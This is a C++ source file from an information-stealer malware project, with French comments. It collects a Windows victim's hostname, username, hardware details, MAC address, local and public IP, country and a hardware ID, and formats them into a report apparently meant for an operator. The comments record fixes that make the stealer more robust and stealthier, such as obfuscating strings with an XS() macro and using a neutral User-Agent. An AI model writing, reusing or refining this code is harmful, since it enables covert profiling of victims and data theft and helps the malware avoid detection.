// stealer/system_info.cpp
#include "system_info.hpp"
#include "../util/xstr.hpp"
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <wbemidl.h>
#include <comdef.h>
#include <iphlpapi.h>
#include <curl/curl.h>
#include <nlohmann/json.hpp>
#include <sstream>
#include <iomanip>
#include <vector>

#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "ws2_32.lib")

using json = nlohmann::json;

namespace stealer {

static size_t wcb(char* p, size_t s, size_t n, std::string* str) {
    str->append(p, s * n);
    return s * n;
}

// ── WMI query ─────────────────────────────────────────────────────────────────
// ORIGINAL : CoInitializeEx appelé sans CoUninitialize -> fuite COM
// ORIGINAL : pas de CoInitializeSecurity -> peut échouer en contexte restreint
static std::string wmi_query(const std::wstring& obj,
                              const std::wstring& field) {
    std::string res;

    // COM init sur ce thread
    HRESULT hr = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    bool com_init = SUCCEEDED(hr) || hr == RPC_E_CHANGED_MODE;
    if (!com_init) return "";

    // Security — obligatoire avant ConnectServer
    CoInitializeSecurity(nullptr, -1, nullptr, nullptr,
                         RPC_C_AUTHN_LEVEL_DEFAULT,
                         RPC_C_IMP_LEVEL_IMPERSONATE,
                         nullptr, EOAC_NONE, nullptr);

    IWbemLocator*  pL = nullptr;
    IWbemServices* pS = nullptr;

    hr = CoCreateInstance(CLSID_WbemLocator, nullptr,
                          CLSCTX_INPROC_SERVER,
                          IID_IWbemLocator,
                          reinterpret_cast<LPVOID*>(&pL));
    if (FAILED(hr) || !pL) {
        if (com_init) CoUninitialize();
        return "";
    }

    hr = pL->ConnectServer(bstr_t(L"ROOT\\CIMV2"),
                           nullptr, nullptr, nullptr,
                           0, nullptr, nullptr, &pS);
    if (FAILED(hr) || !pS) {
        pL->Release();
        if (com_init) CoUninitialize();
        return "";
    }

    CoSetProxyBlanket(pS,
                      RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, nullptr,
                      RPC_C_AUTHN_LEVEL_CALL,
                      RPC_C_IMP_LEVEL_IMPERSONATE,
                      nullptr, EOAC_NONE);

    std::wstring q = L"SELECT " + field + L" FROM " + obj;
    IEnumWbemClassObject* pE = nullptr;
    pS->ExecQuery(bstr_t(L"WQL"), bstr_t(q.c_str()),
                  WBEM_FLAG_FORWARD_ONLY | WBEM_FLAG_RETURN_IMMEDIATELY,
                  nullptr, &pE);

    if (pE) {
        IWbemClassObject* pO = nullptr;
        ULONG r = 0;
        if (pE->Next(WBEM_INFINITE, 1, &pO, &r) == S_OK && pO) {
            VARIANT vt; VariantInit(&vt);
            if (pO->Get(field.c_str(), 0, &vt, nullptr, nullptr) == S_OK
                && vt.vt == VT_BSTR && vt.bstrVal) {
                int len = WideCharToMultiByte(
                    CP_UTF8, 0, vt.bstrVal, -1,
                    nullptr, 0, nullptr, nullptr);
                if (len > 1) {
                    res.resize(len - 1);
                    WideCharToMultiByte(
                        CP_UTF8, 0, vt.bstrVal, -1,
                        res.data(), len, nullptr, nullptr);
                }
            }
            VariantClear(&vt);
            pO->Release();
        }
        pE->Release();
    }

    pS->Release();
    pL->Release();
    if (com_init) CoUninitialize();
    return res;
}

// ── MAC address ───────────────────────────────────────────────────────────────
// ORIGINAL : buf[16] stack-allocated mais GetAdaptersInfo peut avoir besoin
// de plus — crash si plus de 16 adapters
static std::string get_mac() {
    ULONG sz = 0;
    GetAdaptersInfo(nullptr, &sz);
    if (sz == 0) return "";

    std::vector<BYTE> buf(sz);
    auto* info = reinterpret_cast<IP_ADAPTER_INFO*>(buf.data());
    if (GetAdaptersInfo(info, &sz) != NO_ERROR) return "";

    // Cherche le premier adapter avec une vraie MAC (pas loopback)
    while (info) {
        if (info->AddressLength == 6 &&
            !(info->Address[0] == 0 && info->Address[1] == 0 &&
              info->Address[2] == 0 && info->Address[3] == 0 &&
              info->Address[4] == 0 && info->Address[5] == 0)) {
            std::ostringstream ss;
            for (int i = 0; i < 6; ++i) {
                if (i) ss << ":";
                ss << std::hex << std::setw(2)
                   << std::setfill('0')
                   << static_cast<int>(info->Address[i]);
            }
            return ss.str();
        }
        info = info->Next;
    }
    return "";
}

// ── Local IP ──────────────────────────────────────────────────────────────────
// ORIGINAL : WSAStartup sans WSACleanup sur le chemin d'erreur early return
static std::string get_local_ip() {
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return "";

    char hostname[256] = {};
    gethostname(hostname, sizeof(hostname));

    addrinfo hints{};
    hints.ai_family   = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    addrinfo* res = nullptr;

    std::string ip;
    if (getaddrinfo(hostname, nullptr, &hints, &res) == 0 && res) {
        char buf[INET_ADDRSTRLEN] = {};
        inet_ntop(AF_INET,
                  &reinterpret_cast<sockaddr_in*>(res->ai_addr)->sin_addr,
                  buf, sizeof(buf));
        ip = buf;
        freeaddrinfo(res);
    }

    WSACleanup();
    return ip;
}

// ── Public IP + pays ──────────────────────────────────────────────────────────
// ORIGINAL : ip-api.com en clair dans le binaire + pas de User-Agent
// FIX : via XS(), User-Agent neutre, timeout réduit
static std::pair<std::string, std::string> get_ip_country() {
    CURL* curl = curl_easy_init();
    if (!curl) return {"", ""};

    std::string resp;
    curl_easy_setopt(curl, CURLOPT_URL,
                     XS("https://ip-api.com/json"));
    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, wcb);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA,     &resp);
    curl_easy_setopt(curl, CURLOPT_SSL_VERIFYPEER, 1L);
    curl_easy_setopt(curl, CURLOPT_TIMEOUT,        8L);
    curl_easy_setopt(curl, CURLOPT_USERAGENT,
                     XS("Mozilla/5.0 (Windows NT 10.0; Win64; x64)"));

    CURLcode rc = curl_easy_perform(curl);
    curl_easy_cleanup(curl);

    if (rc != CURLE_OK || resp.empty()) return {"", ""};

    auto j = json::parse(resp, nullptr, false);
    if (j.is_discarded()) return {"", ""};
    return {j.value(XS("query"),   std::string{}),
            j.value(XS("country"), std::string{})};
}

// ── Disk serial pour HWID ─────────────────────────────────────────────────────
static std::string get_disk_serial() {
    DWORD vol = 0;
    GetVolumeInformationA(XS("C:\\"),
                          nullptr, 0, &vol,
                          nullptr, nullptr, nullptr, 0);
    std::ostringstream ss;
    ss << std::hex << std::uppercase << vol;
    return ss.str();
}

// ── Main ──────────────────────────────────────────────────────────────────────
SystemInfo collect_system_info() {
    SystemInfo info;

    // Hostname + username
    char buf[256]; DWORD sz = sizeof(buf);
    GetComputerNameA(buf, &sz); info.hostname = buf;
    sz = sizeof(buf);
    GetUserNameA(buf, &sz);     info.username  = buf;

    // WMI
    info.os_version = wmi_query(L"Win32_OperatingSystem", L"Caption");
    info.cpu        = wmi_query(L"Win32_Processor",       L"Name");
    info.gpu        = wmi_query(L"Win32_VideoController", L"Caption");

    // RAM
    MEMORYSTATUSEX ms{}; ms.dwLength = sizeof(ms);
    GlobalMemoryStatusEx(&ms);
    info.ram_total = std::to_string(
        ms.ullTotalPhys / (1024ULL * 1024 * 1024)) + XS(" GB");

    // Réseau
    info.mac_address = get_mac();
    info.ip_local    = get_local_ip();
    auto [ip, country] = get_ip_country();
    info.ip_public = ip;
    info.country   = country;

    // HWID : MAC + serial volume C:
    info.hwid = info.mac_address + XS("-") + get_disk_serial();

    return info;
}

// ── Format ───────────────────────────────────────────────────────────────────
std::string format_system_info(const SystemInfo& info) {
    std::ostringstream ss;
    ss << XS("🖥 Host:   ") << info.hostname    << "\n"
       << XS("👤 User:   ") << info.username    << "\n"
       << XS("🪟 OS:     ") << info.os_version  << "\n"
       << XS("⚙️ CPU:    ") << info.cpu         << "\n"
       << XS("🎮 GPU:    ") << info.gpu         << "\n"
       << XS("🧠 RAM:    ") << info.ram_total   << "\n"
       << XS("🌍 IP pub: ") << info.ip_public
                            << XS(" (") << info.country << XS(")\n")
       << XS("🔌 IP loc: ") << info.ip_local    << "\n"
       << XS("🔗 MAC:    ") << info.mac_address << "\n"
       << XS("🔑 HWID:   ") << info.hwid        << "\n";
    return ss.str();
}

} // namespace stealer